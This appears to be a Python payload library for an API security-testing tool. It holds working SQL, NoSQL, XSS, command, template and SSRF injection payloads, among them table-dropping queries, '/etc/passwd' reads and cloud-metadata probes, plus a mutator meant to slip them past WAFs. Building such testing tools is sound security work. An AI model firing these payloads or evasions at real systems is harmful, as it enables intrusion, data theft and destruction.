"""
Payload databases and mutation engine for API security testing.

Provides attack payloads organized by category, plus a PayloadMutator
class that generates encoding/obfuscation variants of any payload.
"""

import base64
import urllib.parse
import random
import string


# ================================================================
# SQL Injection Payloads
# ================================================================
SQL_INJECTION_PAYLOADS = [
    # Error-based
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "\" OR \"1\"=\"1",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    # Boolean-based blind
    "' AND 1=1--",
    "' AND 1=2--",
    "1 AND 1=1",
    "1 AND 1=2",
    "' AND SUBSTRING(@@version,1,1)='5'--",
    # Time-based blind
    "'; WAITFOR DELAY '0:0:5'--",
    "' OR SLEEP(3)--",
    "1; SELECT pg_sleep(3)--",
    "1' AND SLEEP(5)--",
    # Authentication bypass
    "admin'--",
    "admin' #",
    "' OR 1=1 LIMIT 1--",
    "') OR ('1'='1",
    "' OR ''='",
    # UNION-based data extraction
    "' UNION SELECT username,password FROM users--",
    "' UNION SELECT table_name,NULL FROM information_schema.tables--",
    "1 UNION SELECT ALL FROM information_schema.tables WHERE 2>1--",
    # Stacked queries
    "'; DROP TABLE users;--",
    "'; INSERT INTO users VALUES('hacker','hacked');--",
    # Second-order / stored
    "admin'/*",
    "test'; UPDATE users SET role='admin' WHERE username='test';--",
]


# ================================================================
# NoSQL Injection Payloads (Week 3 addition)
# ================================================================
NOSQL_INJECTION_PAYLOADS = [
    # MongoDB operator injection
    {"$gt": ""},
    {"$ne": ""},
    {"$exists": True},
    {"$regex": ".*"},
    {"$where": "1==1"},
    {"$or": [{"a": 1}, {"b": 1}]},
    # String-based MongoDB injection
    "'; return true; var x='",
    "';return(true);var x='",
    "1; return true",
    '{"$gt":""}',
    '{"$ne":null}',
    '{"$regex":"^admin"}',
    # JSON injection for NoSQL
    "true",
    "false",
    "null",
    "[]",
    '{"$where":"sleep(3000)"}',
]


# ================================================================
# XSS Payloads
# ================================================================
XSS_PAYLOADS = [
    # Basic reflected
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    # Attribute injection
    "\" onmouseover=\"alert('XSS')\"",
    "' onfocus='alert(1)' autofocus='",
    # Encoding bypasses
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "%3Cscript%3Ealert('XSS')%3C/script%3E",
    "&#60;script&#62;alert('XSS')&#60;/script&#62;",
    # Event handlers
    "<body onload=alert('XSS')>",
    "<input type=text value='x' onclick=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    # Polyglot
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//",
    # DOM-based
    "javascript:alert(document.domain)",
    # Template injection probes (detect if rendered)
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
]


# ================================================================
# Command Injection Payloads
# ================================================================
COMMAND_INJECTION_PAYLOADS = [
    # Unix-based
    "; ls -la",
    "| cat /etc/passwd",
    "& whoami",
    "$(whoami)",
    "`id`",
    "; sleep 5",
    "| sleep 5",
    "& sleep 5",
    # Chained
    "|| whoami",
    "&& id",
    # Encoded
    "%0als",
    "test%0aid",
    # Blind command injection
    "; ping -c 3 127.0.0.1",
    "| curl http://127.0.0.1:11111",
    # Newline injection
    "test\nwhoami",
    "test\r\nwhoami",
]


# ================================================================
# SSRF Payloads (Week 3 addition)
# ================================================================
SSRF_PAYLOADS = [
    # Localhost variants
    "http://127.0.0.1",
    "http://localhost",
    "http://0.0.0.0",
    "http://[::1]",
    "http://127.1",
    "http://0177.0.0.1",      # Octal
    "http://2130706433",       # Decimal
    "http://0x7f000001",       # Hex
    # Cloud metadata endpoints
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/metadata/v1/",
    # Internal network probes
    "http://192.168.1.1",
    "http://10.0.0.1",
    "http://172.16.0.1",
    # Protocol smuggling
    "file:///etc/passwd",
    "dict://127.0.0.1:11211/stat",
    "gopher://127.0.0.1:25/_HELO",
    # Redirect bypass
    "http://127.0.0.1.nip.io",
    "http://localtest.me",
]


# ================================================================
# Path Traversal Payloads (Week 3 addition)
# ================================================================
PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "..\\..\\..\\etc\\passwd",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..%252f..%252f..%252fetc%252fpasswd",  # Double encoding
    "..%c0%af..%c0%afetc/passwd",            # UTF-8 overlong
    "/etc/passwd%00.jpg",                     # Null byte
    "....//....//etc/passwd",
    "..;/..;/..;/etc/passwd",                 # Tomcat bypass
]


# ================================================================
# Template Injection Payloads (Week 3 addition)
# ================================================================
TEMPLATE_INJECTION_PAYLOADS = [
    # Jinja2 / Python
    "{{7*7}}",
    "{{config}}",
    "{{self.__class__.__mro__}}",
    "${7*7}",
    "#{7*7}",
    # Java / Freemarker
    "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}",
    "${T(java.lang.Runtime).getRuntime().exec('id')}",
    # ERB / Ruby
    "<%= 7*7 %>",
    "<%= system('id') %>",
    # Detection probes
    "{{7*'7'}}",
    "{{dump(app)}}",
    "[[${7*7}]]",
    "a]]}}{%set x=7*7%}{{x}}",
]


# ================================================================
# Format String Payloads (Week 3 addition)
# ================================================================
FORMAT_STRING_PAYLOADS = [
    "%s%s%s%s%s",
    "%x%x%x%x",
    "%n%n%n%n",
    "%p%p%p%p",
    "%d%d%d%d",
    "{0}{1}{2}",
    "%08x." * 20,
    "AAAA%08x.%08x.%08x.%08x",
]


# ================================================================
# Type Confusion Payloads
# ================================================================
TYPE_CONFUSION_PAYLOADS = [
    None,
    True,
    False,
    [],
    {},
    "",
    "null",
    "undefined",
    -1,
    0,
    99999999999999,
    1.5,
    "1e308",
    "NaN",
    "Infinity",
    0,
    1,
    -1,
    True,
    False,
    None,
    [],
    {"__proto__": {"admin": True}},
    {"constructor": {"prototype": {"admin": True}}},
]


# ================================================================
# Boundary Value Payloads
# ================================================================
BOUNDARY_VALUE_PAYLOADS = [
    "",                             # Empty string
    " ",                            # Single space
    "   ",                          # Multiple spaces
    "\t",                           # Tab
    "\n",                           # Newline
    "\r\n",                         # CRLF
    "\x00",                         # Null byte
    "A" * 100,                      # Long string (100)
    "A" * 1000,                     # Long string (1000)
    "A" * 10000,                    # Very long string
    "-1",
    "0",
    "2147483647",                   # INT_MAX
    "-2147483648",                  # INT_MIN
    "9999999999999999999",          # Very large number
    "0.0000000001",                 # Very small float
    "../../../etc/passwd",          # Path traversal
    "..\\..\\..\\etc\\passwd",      # Windows path traversal
    "%00",                          # Null byte encoded
    "%0d%0a",                       # CRLF encoded
    "\u0000",                       # Unicode null
    "\ufeff",                       # BOM
    "test\x00admin",                # Null byte in string
]


# ================================================================
# Header Injection Payloads
# ================================================================
HEADER_INJECTION_PAYLOADS = [
    "X-Forwarded-For: 127.0.0.1",
    "X-Original-URL: /admin",
    "X-Rewrite-URL: /admin",
    "X-Custom-IP-Authorization: 127.0.0.1",
    "X-Forwarded-Host: evil.com",
]


# ================================================================
# Sensitive Data Patterns
# ================================================================
SENSITIVE_DATA_PATTERNS = {
    "password_field": r'"(password|passwd|pass|pwd)"\s*:\s*"[^"]*"',
    "api_key": r'"(api[_-]?key|apikey|api[_-]?secret)"\s*:\s*"[^"]*"',
    "token": r'"(token|access_token|refresh_token|auth_token|secret_token)"\s*:\s*"[A-Za-z0-9\-._~+/]+=*"',
    "email": r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}',
    "ipv4_internal": r'\b(10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})\b',
    "ssn": r'\b\d{3}-\d{2}-\d{4}\b',
    "credit_card": r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13})\b',
    "private_key": r'-----BEGIN (RSA |EC )?PRIVATE KEY-----',
    "stack_trace": r'(Traceback \(most recent call last\)|at [\w.$]+\([\w.]+:\d+\)|Exception in thread)',
    "sql_error": r'(SQL syntax|mysql_fetch|ORA-\d{5}|PostgreSQL|sqlite3\.OperationalError)',
}


# ================================================================
# Weak JWT Secrets
# ================================================================
WEAK_JWT_SECRETS = [
    "secret", "password", "123456", "admin", "key",
    "jwt_secret", "changeme", "test", "default", "supersecret",
    "mykey", "token_secret", "hs256_secret", "development",
    "12345678", "qwerty", "letmein", "",
]


# ================================================================
# Payload Mutator (Week 3 addition)
# ================================================================
class PayloadMutator:
    """
    Generates obfuscated/encoded variants of attack payloads
    to bypass WAF and input filtering.

    Mutation strategies:
    - URL encoding (single and double)
    - HTML entity encoding
    - Unicode normalization tricks
    - Case toggling
    - Null byte insertion
    - Whitespace substitution
    - Comment insertion (SQL/JS)
    - Concatenation split
    """

    @staticmethod
    def mutate(payload: str, strategies: list = None, max_variants: int = 10) -> list:
        """
        Generate mutated variants of a payload.

        Args:
            payload: Original payload string
            strategies: List of strategy names to use (None = all)
            max_variants: Maximum number of variants to generate

        Returns:
            List of (strategy_name, mutated_payload) tuples
        """
        all_strategies = {
            "url_encode": PayloadMutator._url_encode,
            "double_url_encode": PayloadMutator._double_url_encode,
            "html_entity": PayloadMutator._html_entity,
            "unicode_escape": PayloadMutator._unicode_escape,
            "case_toggle": PayloadMutator._case_toggle,
            "null_byte": PayloadMutator._null_byte,
            "whitespace_sub": PayloadMutator._whitespace_sub,
            "comment_insert": PayloadMutator._comment_insert,
            "concat_split": PayloadMutator._concat_split,
            "base64_wrap": PayloadMutator._base64_wrap,
        }

        if strategies:
            active = {k: v for k, v in all_strategies.items() if k in strategies}
        else:
            active = all_strategies

        variants = []
        for name, func in active.items():
            try:
                mutated = func(payload)
                if mutated and mutated != payload:
                    variants.append((name, mutated))
            except Exception:
                pass

            if len(variants) >= max_variants:
                break

        return variants[:max_variants]

    @staticmethod
    def _url_encode(payload: str) -> str:
        return urllib.parse.quote(payload, safe="")

    @staticmethod
    def _double_url_encode(payload: str) -> str:
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")

    @staticmethod
    def _html_entity(payload: str) -> str:
        return "".join(f"&#{ord(c)};" for c in payload)

    @staticmethod
    def _unicode_escape(payload: str) -> str:
        return "".join(f"\\u{ord(c):04x}" if not c.isalnum() else c for c in payload)

    @staticmethod
    def _case_toggle(payload: str) -> str:
        return payload.swapcase()

    @staticmethod
    def _null_byte(payload: str) -> str:
        mid = len(payload) // 2
        return payload[:mid] + "%00" + payload[mid:]

    @staticmethod
    def _whitespace_sub(payload: str) -> str:
        """Replace spaces with alternative whitespace."""
        alternatives = ["\t", "%09", "%0a", "%0d", "/**/", "+"]
        replacement = random.choice(alternatives)
        return payload.replace(" ", replacement)

    @staticmethod
    def _comment_insert(payload: str) -> str:
        """Insert SQL/JS comments inside keywords."""
        # Insert /**/ inside common SQL keywords
        for kw in ["SELECT", "UNION", "FROM", "WHERE", "AND", "OR"]:
            if kw in payload.upper():
                mid = len(kw) // 2
                commented = kw[:mid] + "/**/" + kw[mid:]
                payload = payload.replace(kw, commented, 1)
                payload = payload.replace(kw.lower(), commented.lower(), 1)
                break
        return payload

    @staticmethod
    def _concat_split(payload: str) -> str:
        """Split string using SQL concatenation."""
        if "'" in payload:
            return payload.replace("'1'", "'1'||''", 1)
        return payload

    @staticmethod
    def _base64_wrap(payload: str) -> str:
        return base64.b64encode(payload.encode()).decode()

    @staticmethod
    def generate_random_payload(length: int = 20) -> str:
        """Generate a random alphanumeric payload for baseline fuzzing."""
        return "".join(random.choices(string.ascii_letters + string.digits, k=length))

    @staticmethod
    def generate_format_variants(payload: str) -> list:
        """Generate payload in multiple encoding formats."""
        variants = [
            ("original", payload),
            ("url_encoded", urllib.parse.quote(payload)),
            ("base64", base64.b64encode(payload.encode()).decode()),
            ("hex", payload.encode().hex()),
        ]
        return variants
